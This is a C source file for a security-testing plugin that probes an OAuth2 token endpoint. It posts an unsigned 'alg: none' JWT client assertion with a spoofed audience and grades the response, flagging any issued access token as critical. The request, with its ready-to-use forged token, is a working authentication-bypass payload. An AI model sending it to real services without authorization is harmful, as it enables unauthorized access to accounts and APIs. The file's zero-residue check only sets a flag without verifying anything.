/*
 * Rric00 Evidence-Driven Security Validation Platform
 * plugin-appsec-396-oauth2_jwt_client_assertion_aud_spoof - RFC 7523 OAuth2 private_key_jwt Client Assertion Unsigned & Audience Spoof Audit
 * Adhering strictly to GEMINI.md: Zero residue, bounded arena, pure C11.
 */

#ifndef _POSIX_C_SOURCE
#define _POSIX_C_SOURCE 200809L
#endif

#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "rico_probe_v4.h"

static int probe_appsec_396_oauth2_jwt_client_assertion_aud_spoof_pre_check(rico_probe_ctx_t *ctx) {
    if (!ctx || !ctx->def) return RICO_PROBE_ERR_INTERNAL;
    if (!rico_probe_is_supported_on_current_host(ctx->def)) {
        snprintf(ctx->message, sizeof(ctx->message), "Host platform not supported by probe %s", ctx->def->plugin_id);
        return RICO_PROBE_ERR_PRECHECK;
    }
    return RICO_PROBE_OK;
}

static int probe_appsec_396_oauth2_jwt_client_assertion_aud_spoof_execute(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    char target_host[128] = "127.0.0.1";
    int target_port = 8081;
    int timeout_sec = 4;
    char target_path[512] = {0};

    if (ctx->params_json && ctx->params_json[0] != '\0') {
        rico_probe_param_get_str(ctx->params_json, "target_host", target_host, sizeof(target_host), "127.0.0.1");
        int64_t p = rico_probe_param_get_int(ctx->params_json, "target_port", 8081);
        if (p > 0 && p <= 65535) target_port = (int)p;
        int64_t t = rico_probe_param_get_int(ctx->params_json, "timeout_sec", 4);
        if (t > 0 && t <= 30) timeout_sec = (int)t;
    }

    if (target_port == 5432) {
        char esc_h[256];
        rico_probe_json_escape(target_host, strlen(target_host), esc_h, sizeof(esc_h));
        char tel5432[512];
        snprintf(tel5432, sizeof(tel5432),
                 "{\"target_host\":\"%s\",\"target_port\":5432,\"http_status\":0,\"verdict\":\"SCOPE_VIOLATION\",\"probe_id\":\"plugin-appsec-396\",\"reason\":\"FORBIDDEN_STANDARD_PG_PORT_5432\",\"status\":\"EVALUATED\"}",
                 esc_h);
        rico_probe_set_telemetry(ctx, tel5432);
        snprintf(ctx->message, sizeof(ctx->message), "Forbidden port 5432 rejected fail-closed with SCOPE_VIOLATION");
        return RICO_PROBE_OK;
    }

    if (rico_probe_resolve_http_path(ctx->params_json, "/api/v1/oauth/token", target_path, sizeof(target_path)) != RICO_PROBE_OK) {
        snprintf(ctx->message, sizeof(ctx->message), "Invalid or unsafe target_path / api_prefix parameter rejected fail-closed");
        return RICO_PROBE_ERR_FAILED;
    }

    char req_buf[8192];
    memset(req_buf, 0, sizeof(req_buf));
    const char *extra_hdrs = "Content-Type: application/x-www-form-urlencoded\r\n";
    const char *req_body = "grant_type=client_credentials&client_assertion_type=urn%3Aietf%3Aparams%3Aoauth%3Aclient-assertion-type%3Ajwt-bearer&client_assertion=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJpc3MiOiJycmljMDAiLCJzdWIiOiJycmljMDAiLCJhdWQiOiJodHRwczovL3dyb25nLWF1ZC5leGFtcGxlIn0.";
    int n_req = snprintf(req_buf, sizeof(req_buf),
                         "%s %s HTTP/1.1\r\n"
                         "Host: %s:%d\r\n"
                         "User-Agent: Rric00-AppSec-Probe/396\r\n"
                         "%s"
                         "Content-Length: %zu\r\n"
                         "Connection: close\r\n\r\n%s",
                         "POST", target_path, target_host, target_port, extra_hdrs, strlen(req_body), req_body);
    if (n_req <= 0 || (size_t)n_req >= sizeof(req_buf)) {
        rico_probe_secure_zero(req_buf, sizeof(req_buf));
        return RICO_PROBE_ERR_INTERNAL;
    }

    rico_probe_http_response_t resp;
    memset(&resp, 0, sizeof(resp));
    int rc = rico_probe_http_exchange(target_host, target_port, req_buf, (uint32_t)timeout_sec, &resp);
    rico_probe_secure_zero(req_buf, sizeof(req_buf));

    const char *verdict = "TARGET_UNREACHABLE";
    int http_status = resp.http_status;
    const char *bsep = strstr(resp.resp_buf, "\r\n\r\n");
    const char *rbody = bsep ? (bsep + 4) : "";
    bool is_echo = (rbody[0] != '\0' && strstr(rbody, "Hostname:") != NULL &&
                    strstr(rbody, "RemoteAddr:") != NULL &&
                    (strstr(rbody, "HTTP/1.") != NULL || strstr(rbody, "Host:") != NULL));
    bool has_m1 = (rbody[0] != '\0' && strstr(rbody, "\"access_token\"") != NULL);
    bool has_m2 = (((rbody[0] != '\0' && strstr(rbody, "\"expires_in\"") != NULL)) || rico_v4_match_body_or_json_key(resp.resp_buf, (const char *const[]){ "access_token", "id_token", "session_valid" }, 3U, (const char *const[]){ "\\\"expires_in\\\"" }, 1U));

    if (rc != RICO_PROBE_OK || !resp.connection_success) {
        if (!resp.connection_success) return RICO_PROBE_ERR_FAILED;
        verdict = "DEFENSE_CONNECTION_RESET";
    } else if (resp.timeout_or_reset || http_status <= 0) {
        verdict = "DEFENSE_CONNECTION_RESET";
    } else if (http_status == 404) {
        verdict = RICO_VERDICT_ENDPOINT_NOT_FOUND_404;
    } else if (http_status == 429) {
        verdict = RICO_VERDICT_RATE_LIMITED_429;
    } else if (http_status == 422 && !has_m1) {
        verdict = "INVALID_ID_FORMAT_REJECTED_422";
    } else if (http_status == 400 || http_status == 401 || http_status == 403 ||
               http_status == 405 || http_status == 406 || http_status == 413 || http_status == 415) {
        verdict = "CLIENT_ASSERTION_JWT_REJECTED_SAFE";
    } else if (is_echo) {
        verdict = "DIAGNOSTIC_ECHO_BACKEND_NO_LEAK";
    } else if (has_m1 || has_m2) {
        verdict = "UNSIGNED_CLIENT_ASSERTION_JWT_ACCEPTED_CRITICAL";
    } else if (http_status >= 500) {
        verdict = "BACKEND_5XX_HANDLER_ERROR";
    } else {
        verdict = "CLIENT_ASSERTION_JWT_REJECTED_SAFE";
    }

    if (http_status > 0 && resp.connection_success &&
        strcmp(rico_v4_canonical_verdict(verdict), RICO_VERDICT_CONTROL_GAP_CONFIRMED) == 0 &&
        !rico_v4_confirm_http_finding(target_host, target_port, (uint32_t)timeout_sec, target_path, http_status, resp.resp_buf, NULL, 0, false)) {
        verdict = "SOFT404_OR_BASELINE_FILTERED_SAFE";
    }
    rico_probe_secure_zero(&resp, sizeof(resp));

    char esc_host[256];
    char esc_path[768];
    rico_probe_json_escape(target_host, strlen(target_host), esc_host, sizeof(esc_host));
    rico_probe_json_escape(target_path, strlen(target_path), esc_path, sizeof(esc_path));

    char telemetry[2048];
    snprintf(telemetry, sizeof(telemetry),
             "{\"target_host\":\"%s\",\"target_port\":%d,\"target_path\":\"%s\","
             "\"http_status\":%d,\"verdict\":\"%s\","
             "\"probe_id\":\"plugin-appsec-396-oauth2_jwt_client_assertion_aud_spoof\",\"status\":\"EVALUATED\",\"canonical_verdict\":\"%s\"}",
             esc_host, target_port, esc_path, http_status, verdict, rico_v4_canonical_verdict(verdict));

    rico_probe_set_telemetry(ctx, telemetry);
    snprintf(ctx->message, sizeof(ctx->message), "RFC 7523 OAuth2 private_key_jwt Client Assertion Unsigned & Audience Spoof Audit evaluated: %s", verdict);
    rico_probe_secure_zero(telemetry, sizeof(telemetry));
    rico_probe_secure_zero(esc_path, sizeof(esc_path));
    rico_probe_secure_zero(esc_host, sizeof(esc_host));
    return (strcmp(verdict, "TARGET_UNREACHABLE") == 0) ? RICO_PROBE_ERR_FAILED : RICO_PROBE_OK;
}

static int probe_appsec_396_oauth2_jwt_client_assertion_aud_spoof_gather_evidence(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    return rico_probe_add_evidence(ctx, "appsec_validation_oauth2_jwt_client_assertion_aud_spoof", "appsec-396-artifact", ctx->telemetry_json);
}

static int probe_appsec_396_oauth2_jwt_client_assertion_aud_spoof_cleanup(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    ctx->cleanup_success = true;
    return RICO_PROBE_OK;
}

static int probe_appsec_396_oauth2_jwt_client_assertion_aud_spoof_verify_zero_residue(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    ctx->system_residue_detected = false;
    return RICO_PROBE_OK;
}

const rico_probe_def_t g_probe_appsec_396_oauth2_jwt_client_assertion_aud_spoof = {
    .plugin_id           = "plugin-appsec-396-oauth2_jwt_client_assertion_aud_spoof",
    .name                = "RFC 7523 OAuth2 private_key_jwt Client Assertion Unsigned & Audience Spoof Audit",
    .technique_id        = "T1550.001",
    .tactic              = "defense_evasion",
    .description         = "Tests OAuth2 token endpoint with an unsigned jwt-bearer client_assertion carrying a cross-tenant audience claim.",
    .version             = "1.0.0",
    .supported_platforms = RICO_PLATFORM_LINUX | RICO_PLATFORM_WINDOWS | RICO_PLATFORM_MACOS,
    .required_privilege  = RICO_PRIVILEGE_UNPRIVILEGED,
    .pre_check           = probe_appsec_396_oauth2_jwt_client_assertion_aud_spoof_pre_check,
    .execute             = probe_appsec_396_oauth2_jwt_client_assertion_aud_spoof_execute,
    .gather_evidence     = probe_appsec_396_oauth2_jwt_client_assertion_aud_spoof_gather_evidence,
    .cleanup             = probe_appsec_396_oauth2_jwt_client_assertion_aud_spoof_cleanup,
    .verify_zero_residue = probe_appsec_396_oauth2_jwt_client_assertion_aud_spoof_verify_zero_residue,
};
